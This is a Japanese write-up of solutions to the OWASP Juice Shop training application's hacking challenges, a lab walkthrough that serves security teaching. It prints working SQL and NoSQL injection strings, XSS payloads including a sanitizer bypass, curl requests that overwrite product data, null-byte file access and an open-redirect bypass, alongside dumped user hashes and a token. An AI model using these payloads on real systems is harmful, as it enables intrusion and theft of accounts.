## エクスプロイト手順まとめ

参考サイト  
https://incognitjoe.github.io/hacking-the-juice-shop.html  
https://github.com/apox64/OWASP-Juice-Shop-Write-Up/blob/master/juice-shop-writeup.md
https://bkimminich.gitbooks.io/pwning-owasp-juice-shop/content/appendix/solutions.html

### 1.Score Board
ページソースを表示すると下記がコメントアウトされていることがわかる
```
<!--
<li class="dropdown">
    <a href="#/score-board">Score Board</a>
</li>
-->
```

上記スコアボードページにアクセスすることで達成

### 2.Error Handling
エラー制御が正しく行われていない場合、意図的にエラーとなるような入力をすることで  
バックエンドの情報を取得できることがある  
ログインページにおいて  
メールアドレス：'  
パスワード：[任意の文字列]  
とすることでSQLエラーが発生し、SQLiteを使用していること、テーブル名、カラム名が確認できる
```
{
	"error": {
		"message": "SQLITE_ERROR: unrecognized token: \"4124bc0a9335c27f086f24ba207a4912\"",
		"stack": "Error: SQLITE_ERROR: unrecognized token: \"4124bc0a9335c27f086f24ba207a4912\"",
		"errno": 1,
		"code": "SQLITE_ERROR",
		"sql": "SELECT * FROM Users WHERE email = ''' AND password = '4124bc0a9335c27f086f24ba207a4912'"
	}
}
```

### 3.XSS Tier 1
検索ボックスに下記を入力することでXSSが実行できてしまう
```
<script>alert("XSS1")</script>
```

### 4.Five-Star Feedback
8.Login Adminを実行後、/administrationにアクセス  
カスタマーフィードバックの削除が実行できるので星5のものを削除し達成

### 5.Confidential Document
会社概要ページにアクセスすると  
[しくだらないことにご興味がおありでしたら、弊サイトの退屈な利用規約をご確認ください]  
上記リンクのパスが/ftp/***となっていることがわかる  
上記パスにあるファイルにアクセスすることで達成

### 6.Admin Section
デベロッパーツールを開き、/dist/juice-shop.min.jsの中身を確認すると、
```
"use strict";
e.when("/administration", {
  templateUrl: "views/Administration.html",
  controller: "AdministrationController"
})
```
views/Administration.htmlというパスがあることがわかる
アクセスすることで達成

### 7.Zero Stars
お問い合わせページにアクセスし、コメントに文字列を記入、  
デベロッパーツールを開き、[提出]のhtmlを確認するとdisabeldが確認できる  
disabledを削除し[提出]を押下すると星0でのフィードバックが送信できる

### 8.Login Admin
ログインページより、下記アイパスにてログインを実行する  
メールアドレス：```' or 1=1--```  
パスワード：[任意の文字列] 

下記のようなSQLを発行している場合、
```
SELECT uid FROM account_table WHERE uid='ユーザID' AND pw='パスワード'
```
下記のようなSQLとなり、
```
SELECT uid FROM account_table WHERE uid='' OR 1=1--' AND pw='任意の文字列'
```
SQLが常に真となってしまう

文字列「' OR 1=1--」には、次のような意味がある

```
'： ひとつ前の「'」と対となり、文字列定数を終わらせる
OR 1=1： uidの値に関係なく、検索条件を、真とさせる
--： それ以降の内容をコメントとして無視させる
```

### 9.Password Strength
adminユーザでログインし、/administrationページに遷移した際、  
デベロッパーツールのネットワークタブを確認すると下記を読み込んでいることがわかる
```
/rest/user/authentication-details/
```
上記のレスポンスを確認すると、全ユーザのメールアドレス、ハッシュパスワードが表示されていることが確認できる
```
{
	"JSON": {
		"status": "success",
		"data": [
			{
				"id": 1,
				"email": "admin@juice-sh.op",
				"password": "0192023a7bbd73250516f069df18b500",
				"createdAt": "2019-12-10T03:20:57.000Z",
				"updatedAt": "2019-12-10T03:20:57.000Z",
				"token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MSwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInBhc3N3b3JkIjoiMDE5MjAyM2E3YmJkNzMyNTA1MTZmMDY5ZGYxOGI1MDAiLCJjcmVhdGVkQXQiOiIyMDE5LTEyLTEwIDAzOjIwOjU3LjAwMCArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDE5LTEyLTEwIDAzOjIwOjU3LjAwMCArMDA6MDAifSwiaWF0IjoxNTc1OTQ4NjU5LCJleHAiOjE1NzU5NjY2NTl9.sxtd19f_9DMGC1I-Taw0tfoEiN2_TcsFeDn2xQta7pY"
			},
			{
				"id": 2,
				"email": "jim@juice-sh.op",
				"password": "e541ca7ecf72b8d1286474fc613e5e45",
				"createdAt": "2019-12-10T03:20:57.000Z",
				"updatedAt": "2019-12-10T03:20:57.000Z"
			},
			{
				"id": 3,
				"email": "bender@juice-sh.op",
				"password": "0c36e517e3fa95aabf1bbffc6744a4ef",
				"createdAt": "2019-12-10T03:20:57.000Z",
				"updatedAt": "2019-12-10T03:20:57.000Z"
			},
			{
				"id": 4,
				"email": "bjoern.kimminich@googlemail.com",
				"password": "448af65cf28e8adeab7ebb1ecff66f15",
				"createdAt": "2019-12-10T03:20:57.000Z",
				"updatedAt": "2019-12-10T03:20:57.000Z"
			},
			{
				"id": 5,
				"email": "ciso@juice-sh.op",
				"password": "861917d5fa5f1172f931dc700d81a8fb",
				"createdAt": "2019-12-10T03:20:57.000Z",
				"updatedAt": "2019-12-10T03:20:57.000Z"
			},
			{
				"id": 6,
				"email": "support@juice-sh.op",
				"password": "d57386e76107100a7d6c2782978b2e7b",
				"createdAt": "2019-12-10T03:20:57.000Z",
				"updatedAt": "2019-12-10T03:20:57.000Z"
			}
		]
	},
	"応答ペイロード": {
		"EDITOR_CONFIG": {
			"text": "{\"status\":\"success\",\"data\":[{\"id\":1,\"email\":\"admin@juice-sh.op\",\"password\":\"0192023a7bbd73250516f069df18b500\",\"createdAt\":\"2019-12-10T03:20:57.000Z\",\"updatedAt\":\"2019-12-10T03:20:57.000Z\",\"token\":\"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MSwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInBhc3N3b3JkIjoiMDE5MjAyM2E3YmJkNzMyNTA1MTZmMDY5ZGYxOGI1MDAiLCJjcmVhdGVkQXQiOiIyMDE5LTEyLTEwIDAzOjIwOjU3LjAwMCArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDE5LTEyLTEwIDAzOjIwOjU3LjAwMCArMDA6MDAifSwiaWF0IjoxNTc1OTQ4NjU5LCJleHAiOjE1NzU5NjY2NTl9.sxtd19f_9DMGC1I-Taw0tfoEiN2_TcsFeDn2xQta7pY\"},{\"id\":2,\"email\":\"jim@juice-sh.op\",\"password\":\"e541ca7ecf72b8d1286474fc613e5e45\",\"createdAt\":\"2019-12-10T03:20:57.000Z\",\"updatedAt\":\"2019-12-10T03:20:57.000Z\"},{\"id\":3,\"email\":\"bender@juice-sh.op\",\"password\":\"0c36e517e3fa95aabf1bbffc6744a4ef\",\"createdAt\":\"2019-12-10T03:20:57.000Z\",\"updatedAt\":\"2019-12-10T03:20:57.000Z\"},{\"id\":4,\"email\":\"bjoern.kimminich@googlemail.com\",\"password\":\"448af65cf28e8adeab7ebb1ecff66f15\",\"createdAt\":\"2019-12-10T03:20:57.000Z\",\"updatedAt\":\"2019-12-10T03:20:57.000Z\"},{\"id\":5,\"email\":\"ciso@juice-sh.op\",\"password\":\"861917d5fa5f1172f931dc700d81a8fb\",\"createdAt\":\"2019-12-10T03:20:57.000Z\",\"updatedAt\":\"2019-12-10T03:20:57.000Z\"},{\"id\":6,\"email\":\"support@juice-sh.op\",\"password\":\"d57386e76107100a7d6c2782978b2e7b\",\"createdAt\":\"2019-12-10T03:20:57.000Z\",\"updatedAt\":\"2019-12-10T03:20:57.000Z\"}]}",
			"mode": "application/json"
		}
	}
}
```
adminユーザとしてログインしたいため、adminユーザのハッシュパスワードで検索をしてみると、  
それが```admin123```という文字列のハッシュであることがわかる  
上記の情報使用し、adminユーザとしてログインし、達成

### 10.Basket Access
adminユーザでログインした状態で買い物かごページに遷移する  
デベロッパーツールのネットワークタブを確認すると、
```
1
```
というリクエストが確認できる  
詳細を見てみると、  
```
/rest/basket/1
```
へのリクエストということがわかる  
firefoxの[編集して再送信]を利用し、1 -> 2等に変えてみるとuser_no:2の買い物かごにアクセスできたことが確認できる  
これで達成

### 11.Forgotten Sales Backup
5.Confidential Documentで利用した、/ftpディレクトリにアクセス  
```
coupons_2013.md.bak
```
というファイルが存在することが確認できる  
そのままアクセスしようとしても403エラーが返却される  
会社概要ページの利用規約のリンクを確認すると下記のパラメータが付与されている  
```
/ftp/legal.md?md_debug=true
```
下記のようにパラメータを付与してもエラーがでるが、
```
/ftp/coupons_2013.md.bak?md_debug=true
```
下記のようにパラメータを変更するとファイルにアクセスができ、達成できる
```
/ftp/coupons_2013.md.bak?md_debug=.md
```

### 12.Weird Crypto
9.Password Strengthで取得したユーザのパスワードに着目する  
ハッシュ値は全て32桁となっており、md5のアウトプットと一致する  
md5 decryptをしてみると、平文パスワードとなることがわかる  
お問い合わせから```md5```と送信し、達成

### 13.Christmas Special
ログインの際にSQLインジェクションが可能なことがわかっているので、  
商品検索でのどうようなことができないか試してみる  

ログインした状態で商品検索ボックスに
```
test'
```
等のキーワードを渡してみる（シングルクォート付きで）  
デベロッパーツールのネットワークタブを開き、
```
search?q=test'
```
というリクエストが確認できるため、詳細を見てみると、  
```
Error: SQLITE_ERROR: near "'%'": syntax error
SELECT * FROM Products WHERE ((name LIKE '%test'%' OR description LIKE '%test'%') AND deletedAt IS NULL) ORDER BY name
```
エラー情報とともに商品テーブルの情報も確認できる  
```
deletedAt IS NULL
```
に着目すると、物理削除ではなく論理削除をしているということが推測できる  
```
christmas%25'))--
```
上記で検索することにより、
```
SELECT * FROM Products WHERE ((name LIKE '%christmas%'))--
```
というSQLを組み立てることができる  
%25 -> %(URLエンコード)  

表示された商品を買い物かごに追加し、チェックアウトすることで達成

### 14.Reset Jim's Password
8.Login Adminを応用する  
9.Password Strengthでメールアドレスはわかっている  
```
jim@juice-sh.op
```
下記のようにメールアドレス欄に値をいれる  
```
jim@juice-sh.op'--
```
そうすると下記のようなSQLとなり、
```
SELECT uid FROM account_table WHERE uid='jim@juice-sh.op'-- AND password = '任意の文字列'
```
```--```以降が無視され、uidを取得、ログイン成功となる  
達成

### 15.Login Jim
パスワードリマインダーを利用してパスワードを変更する  

秘密の質問は
```
Your eldest siblings middle name?
```
というもの

Jimとはスタートレックシリーズのジェイムズ・Ｔ・カークのことのよう 

[Wiki](https://memory-alpha.fandom.com/ja/wiki/%E3%82%B8%E3%82%A7%E3%82%A4%E3%83%A0%E3%82%BA%E3%83%BB%EF%BC%B4%E3%83%BB%E3%82%AB%E3%83%BC%E3%82%AF)を見てみると、ジョージ・サミュエル・カークという兄弟がいるよう   
George Samuel KirkのSamuelを秘密の質問の回答としていれると達成

### 16.Login Bender
8.Login Adminで使用したSQLインジェクションを流用する  
9.Password Strengthでメールアドレスはわかっているため、  
```
bender@juice-sh.op'--
```
上記をメールアドレスにセットし、  
```
SELECT * FROM USERS WHERE email='bender@juice-sh.op'
```
となるようにしてあげればログイン成功

### 17.XSS Tier 2
クライアントサイドの脆弱性を利用し、XSSを実行せよとのこと  
Burp Suite起動し、準備をしておく  
ログインページ->会員登録へ遷移し、適当なメールアドレス、パスワード、セキュリティクスチョンをセットし、Burp Suiteでインターセプトしておき、会員登録  
Burp Suite側で下記のようにリクエストが確認できる  
```
{
	"email": "test3@test.com",
	"password": "test123",
	"passwordRepeat": "test123",
	"securityQuestion": {
		"id": 10,
		"question": "Company you first work for as an adult?",
		"createdAt": "2019-12-10T14:26:42.000Z",
		"updatedAt": "2019-12-10T14:26:42.000Z"
	},
	"securityAnswer": "test"
}

```
```
"email": "test3@test.com"
```
を下記のように変更し、送信
```
"email": "<script>alert(\"XSS2\")</script>"
```
適当なユーザでログインし、/administrationにアクセスするとXSS2のアラートが確認できる  
達成

### 18.XSS Tier 3
フロントエンドに機能を一切使用せずにXSSを実行せよとのこと

商品検索時のリクエストをデベロッパーツール->ネットワークタブで確認すると、  
```
/api/Products/
```
へ投げていることがわかる  

上記API宛にcurlでリクエストを送信してみる  
ターミナルを立ち上げ、下記をリクエスト  
```
curl -X OPTIONS -D - 'http://[juice shop path]/api/Products/1'
```

レスポンス
```
HTTP/1.1 204 No Content
Server: Cowboy
Connection: keep-alive
X-Powered-By: Express
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET,HEAD,PUT,PATCH,POST,DELETE
Vary: Access-Control-Request-Headers
Content-Length: 0
Date: Tue, 10 Dec 2019 15:52:26 GMT
Via: 1.1 vegur
```

PUTメソッドが使えることがわかったので下記を投げてみる  
```
curl -X PUT "https://[juice shop path]/api/Products/1" -H "Content-Type: application/json" --data-binary '{"description":"<script>alert(\"XSS3\")</script>"}'
```

レスポンス
```
{
	"status": "success",
	"data": {
		"id": 1,
		"name": "Apple Juice (1000ml)",
		"description": "<script>alert(\"XSS3\")</script>",
		"price": 1.99,
		"image": "apple_juice.jpg",
		"createdAt": "2019-12-10T14:26:42.000Z",
		"updatedAt": "2019-12-10T15:53:51.000Z",
		"deletedAt": null
	}
}
```

成功レスポンスが返却され、サイトにアクセスするとXSSが実行されている  
達成

アラートが出続けてしまうので、下記でOFFにできる
```
curl -X PUT "https://[juice shop path]/api/Products/1" -H "Content-Type: application/json" --data-binary '{"description":""}'
```

### 19.User Credentials
商品検索ボックスを使ってUsersテーブルから情報を取得できないか試してみる  
商品検索ボックスに下記を挿入し検索  
```
invalid')) UNION SELECT * FROM USERS--
```

デベロッパーツール->ネットワークタブ->応答でレスポンスを確認する
```
Error: SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns
SELECT * FROM Products WHERE ((name LIKE '%invalid')) UNION SELECT * FROM USERS--%' OR description LIKE '%invalid')) UNION SELECT * FROM USERS--%') AND deletedAt IS NULL) ORDER BY name
```

UNIONが使えそうなのでカラム数を調節する
```
invalid')) UNION SELECT 1,2,3,... FROM USERS--
```

上記のように数が一致するまで増やしてみる

```
invalid')) UNION SELECT 1,2,3,4,5,6,7,8 FROM USERS--
```

上記で一致することがわかったのでUsersテーブルの情報を取得してみる
```
invalid')) UNION SELECT 1,id,email,password,5,6,7,8 FROM USERS--
```

これで目標達成

### 20.Forged Feedback
7.Zero Starsを応用し、ログイン状態で評価を送信しておく  
ネットワークタブ確認し、/api/Feedbacks/を編集し再送信する  
```
{"UserId":1,"comment":"submit","rating":1}
```

上記のUserIdを存在するUserIdに変更して送信すると達成

### 21.Payback Time
商品を買い物かごに追加してみると、その際のAPIは/api/BasketItems/だということがわかる
Burp Suiteを利用し、その際の送信内容を編集してみる
```
{"ProductId":5,"BasketId":"1","quantity":1}
```

上記のようにインターセプトしたパラメータを下記のように編集
```
{"ProductId":25,"BasketId":"1","quantity":-999}
```

買い物かごページに遷移してチェックアウトすることで達成

### 22.Forgotten Developer Backup
/ftpにアクセス  
package.json.bakが確認できるが、11.Forgotten Sales Backupで使用した方法は利用できないよう

[NULLバイト攻撃](https://garop.net/c2/security-null-byte/)を利用してみる

```
/ftp/package.json.bak%2500.md
```

.mdとすることで拡張子を偽装するが、実際は％00で終了していると判定を受けるので、package.json.bakがダウンロードできる  
達成

### 23.Product Tampering
商品一覧にあるOWASP SSL Advanced Forensic Tool (O-Saft)の商品説明欄のMore...のhrefを[http://kimminich.de]に変更する  
18.XSS Tier 3を応用する  
```
curl -X PUT "https://[juice shop path]/api/Products/9" -H "Content-Type: application/json" --data-binary '{"description":"O-Saft is an easy to use tool to show information about SSL certificate and tests the SSL connection according given list of ciphers and various SSL configurations. <a href=¥"http://kimminich.de¥" target=¥"_blank¥">More...</a>"}'
```
上記で達成

### 24.Vulnerable Library
使用されているライブラリで、脆弱性のあるライブラリとバージョンを通知する
22.Forgotten Developer Backupでダウンロードしたpackage.json.bakを確認すると、  
使用しているライブラリが記載されている  

[https://snyk.io/vuln](https://snyk.io/vuln)でライブラリを検索すると  
そのうちのsequelizeに脆弱性があることがわかる  
お問い合わせページより下記を送信することで達成
```
sequelize 1.7
```

### 25.Easter Egg Tier 1
22.Forgotten Developer Backupと同様の手順を使用する
/ftpにアクセスし、eastere.ggをダウンロードする
```
/ftp/eastere.gg%2500.md
```

### 26.Eye Candy
/score-boardの説明欄の[HOT]のcssを確認すると、  
```
/css/geo-bootstrap/img/hot.gif
```
を読み込んでいることがわかる  

デベロッパーツール->コンソールで下記を叩くと
```
document.getElementById("theme")
```
現在のテーマは下記となっていることがわかる
```
bower_components/bootswa…slate/bootstrap.min.css
```

geo-bootstrapをネットで検索すると、Githubのプロジェクトが見つかり、cssは下記のパスとなっていることがわかる
```
geo-bootstrap/swatch/bootstrap.css
```
コンソールより下記を叩き、テーマを変更する
```
document.getElementById("theme").setAttribute("href", "css/geo-bootstrap/swatch/bootstrap.css")
```

達成

※テーマを戻す際は下記
```
document.getElementById("theme").setAttribute("href", "bower_components/bootswatch/slate/bootstrap.min.css")
```

### 27.Upload Size
ターミナルより下記で99kbのファイルを作成する
```
base64 /dev/urandom | head -c 99900 > random.pdf
```

ログイン状態で苦情受付ページに遷移  
Burp Suiteでインターセプトし、メッセージの記入とrandom.pdfをアップロード  
100kbを超えるようにpdfの箇所に文字列を追記する（101文字以上）  
達成

### 28.Upload Type
27.Upload Sizeで作成したファイルを再度アップロードし、Burp Suiteでインターセプト  
下記のfilenameの拡張子を.txt等に変更してアップすることにより達成
```
Content-Disposition: form-data; name="file"; filename="random.pdf"
```

### 29.Login Bjoern
Google Loginがないため達成不可

### 30.Reset Bender's Password
パスワードリマインダーを利用してパスワードを変更する  

秘密の質問は
```
Company you first work for as an adult?
```
というもの

Benderでググると  
```
Bender Bending Rodriguez
```
という、Futuramaというアニメのキャラクターがヒットする  
[Wikipedia](https://en.wikipedia.org/wiki/Bender_(Futurama))を見てみると、  
```
Before meeting Fry and Leela and joining Planet Express (where he currently works as the assistant manager of sales),[7] Bender had a job at the metalworking factory, bending steel girders for the construction of suicide booths.
```
という説明がある  
Suicide Booth Futurama等でググると[こちら](https://futurama.fandom.com/wiki/Suicide_booth)のページがヒットし、  
その中でStop'n'Dropというキーワードが確認できるので、秘密の質問の回答としていれると達成

### 31.NoSQL Injection Tier 1
商品一覧を確認するとレビューアイコンがあり、レビューを行うことができる  
ネットワークタブよりパスを確認し、下記の送信先を
```
https://[juice shop path]/rest/product/1/reviews
```
を下記のようにsleepコマンドを送ると達成
```
https://[juice shop path]/rest/product/sleep(2000)/reviews
```

### 32.NoSQL Injection Tier 2
ログイン状態となり、レビューページへ  
適当なレビューを送信し、ネットワークタブ->ヘッダーから編集して再送信  
```
メソッド -> PATCH
URL -> https://[juice shop path]/rest/product/reviews
ボディ -> {"id":{"$ne":-1},"message":"NoSQL Injection!"}
Content-Length -> ボディの文字数となるように（上記の場合、46）
```

送信し、対象の商品のレビュー内容が全てNoSQL Injection!となる  
達成

### 33.Retrieve Blueprint
商品の設計図をダウンロードせよという課題  
商品の中で関連がありそうなのものは
```
OWASP Juice Shop Logo (3D-printed)
```
3Dプリントとあるので設計図となるものがあるはず  
商品の画像をダウンロードして詳細を確認すると
```
機器の製造元：OpenSCAD
機器の機種：https://imgur.com/a/GeHQP
```
とある  
OpenSCADとは何か調べると、3Dモデル作成のための言語ということがわかり、.stlという拡張子となるよう  
ここから先は総当りでいくしかないため、下記をダウンロードすれば達成
```
http://[juice shop path]/public/images/products/JuiceShop.stl
```

### 34.Typosquatting Tier 1
22.Forgotten Developer Backupでダウンロードしたpackage.json.bakを確認し、  
タイポスクワッティング（URLハイジャック）がないか確認する  
dependenciesを一つ一つ検索していくと、
[eplilogue-js](https://www.npmjs.com/package/epilogue-js)ではなくepilogueが正しいものだとわかる  
お問い合わせよりepilogue-jsを送信すると達成

### 35.XSS Tier 4
お問い合わせページよりXSSを試し、ネットワークタブで応答を確認してみると、  
```
{"status":"success","data":{"comment":"","rating":1,"id":9,"updatedAt":"2019-12-11T18:40:03.000Z","createdAt":"2019-12-11T18:40:03.000Z"}}
```
```<script>```が丸ごと消されていることがわかる
package.json.bakのdependenciesより関係していそうなライブラリを探すと、  
```"sanitize-html": "1.4.2"```が関係していそうと推測できる  
2019/12/11時点では最新バージョンが1.20.1となっているため、インストールされているバージョンは古い  
changelogを確認すると、1.4.3では次のようにある  
```
1.4.3: invokes itself recursively until the markup stops changing to guard against this issue. Bump to htmlparser2 version 3.7.x.
```
1.4.2以前ではhtmlタグが再帰的にサニタイズされない問題があったことがわかる  
上記の脆弱性を利用し、
```
<</b>script>alert("XSS4")<</b>/script>
```
デコイとなるタグを用意してあげると、
```
<script>alert("XSS4")</script>
```
上記XSSとして実行される  
達成

### 36.Redirects
各ページの右上、```Fork me on GitHub```バナーのリンクを見てみると下記のようになっている  
```
<a href="/redirect?to=https://github.com/bkimminich/juice-shop" target="_blank" ...</a>
```
上記の```?to=```を任意のURLに変更してみても406エラーが返る  
しかし下記のように変更してあげると、
```
<a href="/redirect?to=https://google.com/?https://github.com/bkimminich/juice-shop" target="_blank" ...</a>
```
指定したURLに飛ぶことができる  
達成

### 37.CSRF
16.Login Benderを利用し、Benderのアカウントにログイン  
試しに現在のパスワードに適当な文字列を入れ、パスワード変更  
ネットワークタブで送信内容を確認すると、下記となっている
```
https://[juice shop path]/rest/user/change-password?current=aaa&new=slurmCl4ssic&repeat=slurmCl4ssic
```
上記からcurrent=を消し、再送信してみると  
```
https://[juice shop path]/rest/user/change-password?current=aaa&new=slurmCl4ssic&repeat=slurmCl4ssic
```
パスワードが変更され、CSRFが成功  
達成

### 38.Easter Egg Tier 2
25.Easter Egg Tier 1でダウンロードしたファイルの中身を確認すると、
```
Oh' wait, this isn't an easter egg at all! It's just a boring text file! The real easter egg can be found here:

L2d1ci9xcmlmL25lci9mYi9zaGFhbC9ndXJsL3V2cS9uYS9ybmZncmUvcnR0L2p2Z3V2YS9ndXIvcm5mZ3JlL3J0dA==
```
とある。  
上記のランダム文字列をBase64デコードし、ROT13変換をかけたパスにアクセスすることで達成

### 39.Extra Language
ネットワークタブで読み込みファイルを確認すると、  
```en.json ja.json```等の言語ファイルが```/i18n/```に設置されていることがわかる  

下記のファイル作成し、
```
#!/usr/bin/python

from itertools import product
from string import ascii_lowercase

length = input("Enter length of words to be generated: ")
print "Generating wordlist with length", length

f = open('wordlist.txt', 'w')

for count, i in enumerate(product(ascii_lowercase, repeat=length)):
    f.write(''.join(i) + '\n')
print "words generated: %d" % count

f.close()
```
一覧を取得する
```
dirb "https://[juice shop path]/i18n/" wordlist.txt -X .json
```
一覧よりサイト上で確認できない言語にアクセスし、達成
```
https://[juice shop path]/i18n/tlh.json
```

### 40.Login CISO
9.Password Strengthで確認した、ciso@juice-sh.opのアカウントにログインする  
ログインページの[ログイン情報を記憶する]に着目する  
[ログイン情報を記憶する]にチェックし、適当なアカウントでのログイン後、  
```X-User-Email: [ログインアカウントのメールアドレス]```が追加されるようになる  
ログアウトし、メールアドレスにciso@juice-sh.opをセット、適当なパスワードをセットし、  
[ログイン情報を記憶する]にチェックし、ログイン実行  
ログインに失敗するが、HTTPヘッダに```X-User-Email ciso@juice-sh.op```が追加されている  
この状態でGoogleアカウントでログイン実行するとログイン成功　達成  
※Googleアカウントログインが表示されていない場合、要求ボディに
```"oauth":"true"```を追加し、Content-Lengthも修正し、ログイン実行で達成できる

### 41.Reset Bjoern's Password
```bjoern.kimminich@googlemail.com```のパスワードを再設定することが課題  
秘密の質問は下記となっている  
```
Your ZIP/postal code when you were a teenager?
```
Bjoern OWASPで検索すると、Bjoern Kimminichという人名だとわかる  
Bjoern Kimminichで再度検索するとFacebookアカウントが存在する  
出身と学校がユーテルゼンとわかる  
ユーテルゼン　郵便番号で検索すると```25436```だとわかるため、  
郵便番号を秘密の質問の回答として投げてみるが失敗  
[Wikipedia](https://ja.wikipedia.org/wiki/%E3%83%89%E3%82%A4%E3%83%84%E3%81%AE%E9%83%B5%E4%BE%BF%E7%95%AA%E5%8F%B7%E4%B8%80%E8%A6%A7)をみると1993年に郵便番号の構成が変わったことがわかる  
[こちら](https://www.alte-postleitzahlen.de/uetersen)をみると```West-2082```とある  
秘密の質問の回答として```West-2082```を投げ、達成

### 42.Find JWT Secret
保留

### 43.Typosquatting Tier 2
保留

### 44.Forged Coupon
22.Forgotten Developer Backupで取得したpackage.json.bakで、  
z85という暗号化のライブラリだということがわかる  
[こちら](https://cryptii.com/pipes/z85-encoder)でデコードしてみると、  
```
JAN13-10
FEB13-10
MAR13-10
APR13-10
```

月・日付・割引率となっていることがわかる  
```DEC19-99```をエンコードし、```l}6D$iw0lK```  
（日付チェックが入っている？　DEC16-99等だとだめだった）
[Twitter](https://twitter.com/owasp_juiceshop)がヒントになる

上記クーポンを利用しチェックアウト  
達成

### 45.Imaginary Challenge
Juice Shopのクッキーをみるとcontinue-codeがある（課題達成後）  
22.Forgotten Developer Backupで取得したpackage.json.bakのなかに  
```hashids```があり、このライブラリが発行に使われている  
[http://hashids.org/](http://hashids.org/)に行くとデモページがあり、  
任意の数字をハッシュすることができる  
```new Hashids```する際の文字列の長さを```8```から```60```にし、  
```hashids.encode```の対象数値を```99```にする  
得られたハッシュ```69OxrZ8aJEgxONZyWoz1Dw4BvXmRGkKgGe9M7k2rK63YpqQLPjnlb5V5LvDj```を送信する  
```
http://[juice shop path]/rest/continue-code/apply/69OxrZ8aJEgxONZyWoz1Dw4BvXmRGkM6Ae9M7k2rK63YpqQLPjnlb5V5LvDj
```
上記に```PUT```で送信し、達成

### 46.Login Support Team
[KeePass 2.x](https://keepass.info/)をインストールする必要があり、  
Windowsを使う必要がある  
保留

### 47.Premium Paywall
保留

以上